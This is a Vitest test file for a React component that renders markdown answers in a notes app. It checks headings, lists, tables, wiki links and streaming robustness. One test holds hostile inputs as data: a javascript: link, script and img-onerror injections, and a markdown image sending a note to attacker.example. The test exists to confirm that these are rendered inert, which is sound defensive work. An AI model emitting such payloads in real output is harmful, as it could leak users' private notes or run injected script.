// @vitest-environment jsdom
import { act } from 'react';
import { createRoot } from 'react-dom/client';
import { beforeAll, describe, expect, it } from 'vitest';
import { AnswerText } from './AnswerText';

beforeAll(() => void Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true }));

const NOTES: Record<string, string> = { CQRS: 'Knowledge/CQRS.md', 'Weekly review': 'Weekly review.md' };

function drawn(markdown: string, { strictLineBreaks } = { strictLineBreaks: true }): HTMLElement {
  const place = document.createElement('div');
  const resolveNote = (target: string) => NOTES[target] ?? null;
  act(() => createRoot(place).render(<AnswerText {...{ markdown, resolveNote, strictLineBreaks }} />));
  const text = place.querySelector<HTMLElement>('.note-prose');
  if (!text) throw new Error('No text was drawn');
  return text;
}
const html = (markdown: string) => drawn(markdown).innerHTML;

describe('the text of an answer', () => {
  it('has the titles, the paragraphs and the emphasis of its markdown', () => {
    expect(html('## Reads\n\nKept **apart** from *writes*, ~~always~~\nmostly, `a * b`.')).toBe(
      '<h2>Reads</h2><p>Kept <strong>apart</strong> from <em>writes</em>, <del>always</del>\nmostly, <code>a * b</code>.</p>',
    );
    expect(html('**bold with _both_** and __bold__')).toBe(
      '<p><strong>bold with <em>both</em></strong> and <strong>bold</strong></p>',
    );
  });

  it.each(['2 * 3 * 4', 'a snake_case_name', 'a__b__c is **', '\\*not this\\*', 'C:\\Users'])(
    'leaves alone the signs that mark nothing: %s',
    (text) => {
      expect(drawn(text).textContent).toBe(text.replaceAll('\\*', '*'));
      expect(drawn(text).querySelector('em')).toBeNull();
    },
  );

  it('breaks its lines as Obsidian does by default', () => {
    expect(drawn('one\ntwo', { strictLineBreaks: false }).innerHTML).toBe('<p>one<br>two</p>');
  });

  it('has lists, one in another, numbered from where they start, and tasks nobody can tick', () => {
    expect(html('- one\n  - under\n  - it\n- two\n\n3. three\n4. four')).toBe(
      '<ul><li>one<ul><li>under</li><li>it</li></ul></li><li>two</li></ul><ol start="3"><li>three</li><li>four</li></ol>',
    );
    const [open, done] = drawn('- [ ] open\n- [x] done').querySelectorAll('input');
    expect([open?.checked, done?.checked, open?.disabled]).toEqual([false, true, true]);
  });

  it('keeps a paragraph of an item in it, after a blank line', () => {
    expect(html('1. one\n\n   more\n\n2. two')).toBe('<ol><li>one<p>more</p></li><li>two</li></ol>');
  });

  it('has quotes, rules and tables', () => {
    expect(html('> said\n> - by one\n\n---')).toBe('<blockquote><p>said</p><ul><li>by one</li></ul></blockquote><hr>');
    expect(html('| Note | Why |\n|---|:-:|\n| [[CQRS\\|it]] | **yes** |\n| alone |')).toBe(
      '<table><thead><tr><th>Note</th><th>Why</th></tr></thead><tbody>' +
        '<tr><td><a href="#Knowledge%2FCQRS.md">it</a></td><td><strong>yes</strong></td></tr>' +
        '<tr><td>alone</td><td></td></tr></tbody></table>',
    );
  });

  it('has a table right under a sentence, without the blank line models forget', () => {
    expect(html('Here it is:\n| a | b |\n|---|---|\n| 1 | 2 |')).toBe(
      '<p>Here it is:</p><table><thead><tr><th>a</th><th>b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>',
    );
    expect(html('this | that\nand more')).toBe('<p>this | that\nand more</p>');
  });

  it('leads to the notes it cites, and marks those that do not exist', () => {
    const links = [
      ...drawn('[[CQRS]], [[Weekly review#Friday|that day]], [[CQRS#Reads]], [[Nope]]').children[0]!.children,
    ];
    expect(links.map((link) => [link.textContent, link.getAttribute('href'), link.className])).toEqual([
      ['CQRS', '#Knowledge%2FCQRS.md', ''],
      ['that day', '#Weekly%20review.md', ''],
      ['CQRS › Reads', '#Knowledge%2FCQRS.md', ''],
      ['Nope', null, 'is-unresolved'],
    ]);
  });

  it('leads out of the vault by http alone', () => {
    const text = drawn(
      '[site](https://example.org/a_(b)) <https://example.org> https://example.org/x. [no](javascript:x)',
    );
    expect([...text.querySelectorAll('a')].map((link) => [link.textContent, link.getAttribute('href')])).toEqual([
      ['site', 'https://example.org/a_(b)'],
      ['https://example.org', 'https://example.org'],
      ['https://example.org/x', 'https://example.org/x'],
    ]);
    expect(text.textContent).toMatch(/no$/);
  });

  it('runs nothing and loads nothing: code, HTML and images are only text', () => {
    const text = drawn(
      '```dataviewjs\nalert(1)\n```\n\n<img src=x onerror=alert(1)><script>alert(1)</script>\n\n' +
        '![leak](https://attacker.example/?note=secret) ![[plan.png]]',
    );
    expect(text.querySelectorAll('img, script, iframe')).toHaveLength(0);
    expect(text.querySelector('pre code')?.textContent).toBe('alert(1)');
    expect(text.textContent).toContain('<script>alert(1)</script>');
    expect(text.innerHTML).not.toContain('attacker.example');
  });

  it('can be drawn at any point while it is written', () => {
    const whole =
      'Say **this** [[CQRS]]:\n\n```js\nconst one = 1;\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n- [x] done';
    for (const end of whole.split('').keys()) expect(() => drawn(whole.slice(0, end))).not.toThrow();
    expect(drawn('```js\nconst one').querySelector('pre')?.textContent).toBe('const one');
  });

  it('is drawn in a moment, however long and unfinished its marks are', () => {
    const start = performance.now();
    for (const mark of ['**a ', '[[a ', '[a](', '`a ', '_a ', '> ', '- ']) drawn(mark.repeat(5000));
    expect(performance.now() - start).toBeLessThan(2000);
  });
});
